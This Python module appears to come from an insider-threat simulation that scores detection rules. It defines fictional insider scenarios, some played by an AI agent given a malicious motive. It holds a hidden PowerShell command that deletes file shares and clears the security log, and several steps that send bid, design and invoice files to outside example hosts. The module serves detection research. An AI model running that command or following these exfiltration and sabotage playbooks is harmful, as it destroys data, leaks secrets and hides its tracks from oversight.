"""Insider templates: the people and places data goes to in the cases a run is meant to show, and one ready-made insider for each case.

Contacts, all fictional and on reserved .example names:
- a competitor's buyer, Glen Marsh, capture manager at Talonridge Systems, a domestic rival bidding on the same programs;
- a foreign recruiter, Anke Vogel, talent partner at Kestrel Aerodyne GmbH, whose careers site pays referral bonuses;
- a reporter, Maya Ortiz of the Daily Ledger, and the paper's tip line (mail and a web form);
- each employee's own accounts: personal webmail at FreeMail and a personal CloudVault folder;
- the Office of Inspector General's fraud hotline (mail and a web form). A report there is protected by law and is the benign counterpart
  of a leak: rules and labels do not treat it as data leaving (`detection.outside`).

A template runs in one of two modes. In `scripted` mode its steps play at fixed times on day 1 and carry their own ground truth. In `goal` mode
the actor, an AI agent, gets the template's motive and target as private circumstances and chooses its own steps. With the offline mock
model, `GoalStandIn` makes those choices by playing the template's steps when their time comes, so a goal run needs no paid model; with a real
model tier the model decides. `run` adds the lab tools, door badges and the rules; `step_events` finds the event each step became.
"""
from __future__ import annotations

import copy
import json

from .badge import BadgeService, with_badges
from .detection.controls import S, benign_scenario
from .detection.detector import MitreDetector
from .endpoint import act_of
from .engine import Run
from .labtools import lab_plugins
from .router import MockProvider, Provider, _toks
from .scenario import defaults
from .telemetry.labels import label_events
from .telemetry.record import RunRecord
from .util import parse_hhmm

# Each employee's own accounts: webmail as first.last.home at FreeMail, and a personal CloudVault folder.
PERSONAL_CLOUD = "https://cloudvault.example/upload"

# Who is outside, where they are reached, and the destination kind a defender's lists give their domain.
CONTACTS = {
    "competitor-buyer": {"name": "Glen Marsh", "title": "capture manager", "org": "Talonridge Systems", "kind": "competitor",
                         "mail": "glen.marsh@talonridge-systems.example", "web": "https://talonridge-systems.example/careers/experienced-hires"},
    "foreign-recruiter": {"name": "Anke Vogel", "title": "talent partner", "org": "Kestrel Aerodyne GmbH", "kind": "competitor",
                          "mail": "anke.vogel@kestrel-aerodyne.example", "web": "https://kestrel-aerodyne.example/careers/referral"},
    "reporter": {"name": "Maya Ortiz", "title": "investigative reporter", "org": "Daily Ledger", "kind": "media", "mail": "m.ortiz@news.example", "web": None},
    "tip-line": {"name": "Daily Ledger tips", "title": "tip line", "org": "Daily Ledger", "kind": "media", "mail": "tips@news.example", "web": "https://news.example/tips"},
    "hotline": {"name": "OIG hotline", "title": "fraud, waste and abuse hotline", "org": "Office of Inspector General", "kind": "hotline",
                "mail": "hotline@oig-hotline.example", "web": "https://oig-hotline.example/report"},
}

COST = "/prog/cost-volume.txt"
DESIGN = "/eng/signal-processing-design.txt"
FIELD_TESTS = "/eng/field-test-results.txt"
INVOICES = "/fin/invoices-march.txt"
PASTE = "https://pastelite.example/"
SCRIPT = ("powershell -NoProfile -WindowStyle Hidden -Command \"Get-ChildItem \\\\fs01\\prog,\\\\fs01\\eng -Recurse -File | "
          "Remove-Item -Force; wevtutil cl Security\"")


def _mail(to, subject, body, attach, ids, at):
    return S("mail.send", {"to": [to], "subject": subject, "body": body, "attachments": [attach]}, ids, at)


def _templates() -> dict[str, dict]:
    buyer, recruiter, reporter, tips, hotline = (CONTACTS[k] for k in ("competitor-buyer", "foreign-recruiter", "reporter", "tip-line", "hotline"))
    return {
        "sell-bid-to-competitor": {
            "case": "sale", "actor": "e_pm",
            "title": "A program manager sells the bid's cost volume to a competitor's capture manager",
            "goal": {"motive": "Money is tight and you were passed over for director. A rival's capture manager offered cash for an edge on the sensor recompete.",
                     "target": f"Sell the cost volume of the sensor recompete bid ({COST}) to {buyer['name']}, {buyer['title']} at {buyer['org']} ({buyer['mail']}).",
                     "window": "work hours", "stealth": 0.4, "allowed_techniques": ["T1567", "T1048.003"]},
            "steps": [S("web.open_page", {"url": buyer["web"]}, at="10:00"),
                      S("files.read", {"path": COST}, at="10:15"),
                      S("web.submit_form", {"url": buyer["web"], "fields": {"name": "D. Whitfield", "email": "dana.whitfield.home@freemail.example",
                        "message": "I can bring you the full cost volume for the sensor recompete, labor rates and fee included, for the right price."}}, ["T1567"], "10:30"),
                      _mail(buyer["mail"], "Pricing for the sensor recompete", "Attached is our cost volume. Payment as we discussed.", COST, ["T1048.003"], "11:00")],
        },
        "sell-design-to-foreign-recruiter": {
            "case": "sale", "actor": "e_eng1",
            "title": "A systems engineer offers an export-controlled design to a foreign recruiter for a job and a bonus",
            "goal": {"motive": "Student loans and an aging parent's care costs. A foreign competitor's recruiter promised a large bonus for proof of radar experience.",
                     "target": f"Give {recruiter['name']}, {recruiter['title']} at {recruiter['org']} ({recruiter['mail']}), the signal processing design ({DESIGN}).",
                     "window": "work hours", "stealth": 0.3, "allowed_techniques": ["T1567", "T1567.002", "T1048.003"]},
            "steps": [S("web.open_page", {"url": recruiter["web"]}, at="10:00"),
                      S("files.read", {"path": DESIGN}, at="10:15"),
                      S("web.submit_form", {"url": recruiter["web"], "fields": {"name": "Ines Okafor", "email": "ines.okafor.home@freemail.example",
                        "message": "Senior radar engineer. I have the complete signal processing design of a fielded sensor and can share it. Interested in relocation and the bonus."}},
                        ["T1567"], "10:30"),
                      S("web.upload_file", {"url": PERSONAL_CLOUD, "path": DESIGN}, ["T1567.002"], "10:45"),
                      _mail(recruiter["mail"], "Design sample", "As promised, the design. Let me know about the offer.", DESIGN, ["T1048.003"], "11:00")],
        },
        "leak-to-media": {
            "case": "media leak", "actor": "e_fin1",
            "title": "A finance analyst sends invoices to a reporter, convinced the company overbills the government",
            "goal": {"motive": "You believe the March invoices bill the agency for hours nobody worked, and that nobody inside will listen.",
                     "target": f"Get the March invoices ({INVOICES}) to {reporter['name']} of the {reporter['org']} ({reporter['mail']}) through the paper's tip line.",
                     "window": "work hours", "stealth": 0.2, "allowed_techniques": ["T1567", "T1048.003"]},
            "steps": [S("web.search", {"query": "Daily Ledger news tip"}, at="10:00"),
                      S("web.open_page", {"url": tips["web"]}, at="10:10"),
                      S("files.read", {"path": INVOICES}, at="10:20"),
                      S("web.submit_form", {"url": tips["web"], "fields": {"contact": "raj.patel.home@freemail.example",
                        "message": "Our invoices-march billing charges the agency for labor hours nobody worked. I can send the invoices."}}, ["T1567"], "10:40"),
                      _mail(reporter["mail"], "Invoices for your story", "The March invoices. Look at the labor hours.", INVOICES, ["T1048.003"], "11:00")],
        },
        "unsanctioned-disclosure": {
            "case": "unsanctioned disclosure", "actor": "e_eng1",
            "title": "A systems engineer comes back at night, prints field test results and posts them publicly",
            "goal": {"motive": "You believe the customer was told the sensor passed field tests it failed, and you want the public to know.",
                     "target": f"After hours, print the field test results ({FIELD_TESTS}) to take home and post what they show on a public paste site.",
                     "window": "after hours", "stealth": 0.5, "allowed_techniques": ["T1052", "T1567"]},
            "steps": [S("badge.swipe", {"door": "main", "direction": "in"}, at="21:00"),
                      S("files.read", {"path": FIELD_TESTS}, at="21:05"),
                      S("print.print_document", {"document": {"path": FIELD_TESTS}, "printer_id": "prn-eng"}, ["T1052"], "21:10"),
                      S("print.release_job", {"printer_id": "prn-eng"}, ["T1052"], "21:12"),
                      S("web.submit_form", {"url": PASTE, "fields": {"title": "What the field tests really showed",
                        "content": "field-test-results: the sensor missed its detection range in three of five runs, and the customer was told it passed."}}, ["T1567"], "21:20"),
                      S("badge.swipe", {"door": "main", "direction": "out"}, at="21:30")],
        },
        "sabotage-by-script": {
            "case": "sabotage", "actor": "e_it1",
            "title": "An IT administrator runs a PowerShell script that deletes other units' files, then clears the logs",
            "goal": {"motive": "Passed over for the IT lead role and about to resign. You want the program to feel it.",
                     "target": "Delete the program office's and engineering's files with a script, then clear the security log and your shell history.",
                     "window": "end of the workday", "stealth": 0.6, "allowed_techniques": ["T1059.001", "AML.T0101", "T1070"]},
            "steps": [S("files.list", {"folder": "/prog"}, at="16:00"),
                      S("shell.run", {"command": SCRIPT}, ["T1059.001", "AML.T0101", "T1070"], "16:05"),
                      S("files.delete", {"path": "/prog/schedule-q2.txt"}, ["AML.T0101"], "16:06"),
                      S("files.delete", {"path": FIELD_TESTS}, ["AML.T0101"], "16:07"),
                      S("shell.clear_logs", {"target": "auth-log"}, ["T1070"], "16:10"),
                      S("shell.clear_logs", {"target": "shell-history"}, ["T1070"], "16:11")],
        },
        "hotline-report": {
            "case": "protected report", "actor": "e_fin1", "benign": True,
            "title": "A finance analyst reports suspected overbilling to the inspector general's hotline",
            "goal": {"motive": "You believe the March invoices bill the agency for hours nobody worked. You want it looked into through the lawful channel.",
                     "target": f"Report the March invoices ({INVOICES}) to the {hotline['org']} {hotline['title']} ({hotline['mail']}).",
                     "window": "work hours", "stealth": 0.0, "allowed_techniques": []},
            "steps": [S("files.read", {"path": INVOICES}, at="10:00"),
                      S("web.open_page", {"url": hotline["web"]}, at="10:20"),
                      S("web.submit_form", {"url": hotline["web"], "fields": {"summary": "Billing for labor hours not worked",
                        "details": "The invoices-march billing charges the agency for labor hours that were not worked.", "contact": "Raj Patel, finance analyst"}}, at="10:30"),
                      _mail(hotline["mail"], "Suspected overbilling", "Attached are the March invoices; the labor hours do not match the timesheets.", INVOICES, [], "10:45")],
        },
    }


TEMPLATES = _templates()
MODES = ("scripted", "goal")


def build(base: dict, template_id: str, mode: str = "scripted", workdays: int = 1) -> dict:
    """The base company, with lab tools and door badges for every role, and the template's actor as its only insider."""
    if mode not in MODES:
        raise ValueError(f"mode must be one of {', '.join(MODES)}")
    t = TEMPLATES[template_id]
    sc = with_badges(benign_scenario(base, workdays))
    source = f"template:{template_id}"
    if mode == "scripted":
        mark = {"benign": {"kind": "protected_report", "ref": source}} if t.get("benign") else {}
        steps = [{**copy.deepcopy(s), "day": 1, "step": i + 1, **mark} for i, s in enumerate(t["steps"])]
        sc["attackers"] = [{"employee": t["actor"], "mode": "scripted", "motive": t["goal"]["motive"], "window": t["goal"]["window"], "steps": steps, "source": source}]
    else:
        sc["attackers"] = [{"employee": t["actor"], "mode": "goal", **copy.deepcopy(t["goal"]), "source": source}]
        sc["run"]["max_actions_per_tick"] = 8  # the evening turn is one tick: every after-hours step must fit in its rounds
    return sc


_STEP = "template step "


def _step_no(thought) -> int | None:
    """The template step a stand-in reply played, from the thought it wrote; None for any other reply."""
    if not isinstance(thought, str) or not thought.startswith(_STEP):
        return None
    return int(thought[len(_STEP):].split(":", 1)[0])


class GoalStandIn(Provider):
    """Offline stand-in for the model of a goal-mode actor. For the agent whose private circumstances name this template's target, it plays the
    template's next step once that step's time has come, as the agent's own choice: a daytime step from its tick on, a step at or after the
    workday's end in the evening turn, which also plays any daytime step a skipped tick left. Every other request goes to the mock model.
    It shows the goal-mode path works end to end: prompt, tools, ground truth, labels and rules. It does not show what a real model would choose."""

    def __init__(self, template_id: str, workday_end: str):
        self.t, self.end, self.mock = TEMPLATES[template_id], workday_end, MockProvider()

    def complete(self, model, system, messages):
        if "Private circumstances: " not in system or json.dumps(self.t["goal"]["target"])[1:-1] not in system:
            return self.mock.complete(model, system, messages)
        ctx = json.loads(messages[-1]["content"])
        day = json.loads(messages[0]["content"])["day_brief"]["day"]
        done = {n for m in messages if m["role"] == "assistant" and (n := _step_no(json.loads(m["content"]).get("thought")))}
        due = [(i, s) for i, s in enumerate(self.t["steps"], 1) if day == 1 and i not in done
               and (ctx.get("after_hours") or (s["time"] < self.end and s["time"] <= ctx["time"]))]
        if not due:
            return self.mock.complete(model, system, messages)
        i, s = due[0]
        text = json.dumps({"thought": f"{_STEP}{i}: {self.t['title']}", "tool": s["tool"], "args": s["args"]})
        return {"text": text, "input_tokens": _toks(system) + sum(_toks(m["content"]) for m in messages), "output_tokens": _toks(text)}


def run(base: dict, template_id: str, mode: str = "scripted", workdays: int = 1, **kw) -> Run:
    """Build and run a template in a workplace run with the lab tools, door badges and the MITRE rules."""
    sc = build(base, template_id, mode, workdays)
    if mode == "goal":
        end = int(parse_hhmm(defaults(sc)["workday_end"]).total_seconds() // 60)
        kw.setdefault("providers", {"mock": GoalStandIn(template_id, f"{end // 60:02d}:{end % 60:02d}")})
    r = Run(sc, extra_plugins=[*lab_plugins(sc), BadgeService()], detectors=[MitreDetector(sc)], workplace=True,
            run_id=kw.pop("run_id", f"{template_id}-{mode}"), **kw)
    r.run_sync()
    return r


def step_events(run: Run, template_id: str) -> list[dict | None]:
    """The event each of the template's steps became, in step order (None for a step that never ran). A stand-in's reply names the step it
    played; otherwise a step is the actor's first unused event with the step's tool and arguments, which finds a scripted step and a model's
    own matching call alike."""
    t = TEMPLATES[template_id]
    events = {e["event_id"]: e for e in run.events()}
    played = {n: events[st["event_id"]] for st in reversed(run.trajectories.steps(t["actor"])) if (n := _step_no(st.get("thought"))) and st["event_id"] in events}
    if played:
        return [played.get(i) for i in range(1, len(t["steps"]) + 1)]
    mine = [e for e in events.values() if e["employee_id"] == t["actor"] and not e["truth"].get("ground_truth_event")]
    used, out = set(), []
    for s in t["steps"]:
        hit = next((e for e in mine if e["event_id"] not in used and e["action"] == s["tool"]
                    and run.bus.detail(e["detail_ref"]).get("args") == s["args"]), None)
        if hit:
            used.add(hit["event_id"])
        out.append(hit)
    return out


def report(run: Run, template_id: str) -> dict:
    """What a template run did, step by step: the event, its outcome, the techniques its truth names, the rules that caught it and its labels."""
    labels: dict[str, list[dict]] = {}
    for lab in label_events(RunRecord.of(run)):
        labels.setdefault(lab["event_id"], []).append(lab)
    caught: dict[str, set[str]] = {}
    events = {e["event_id"]: e for e in run.events()}
    for f in run.findings.all():
        for eid in f["evidence_event_ids"]:  # a rule that read a sensor row caught the act the row came from
            caught.setdefault(act_of(events[eid]) if eid in events else eid, set()).add(f["technique"])
    t = TEMPLATES[template_id]
    rows = []
    for s, e in zip(t["steps"], step_events(run, template_id)):
        rows.append({"time": e["sim_ts"][11:19] if e else None, "tool": s["tool"], "event_id": e["event_id"] if e else None,
                     "outcome": e["result"]["outcome"] if e else None, "technique_ids": s["technique_ids"],
                     "caught_by": sorted(caught.get(e["event_id"], ())) if e else [],
                     "labels": [{k: lab[k] for k in ("kind", "oracle", "dest_kind")} for lab in labels.get(e["event_id"], [])] if e else []})
    return {"template": template_id, "actor": t["actor"], "case": t["case"], "stop_reason": run.stop_reason, "steps": rows}
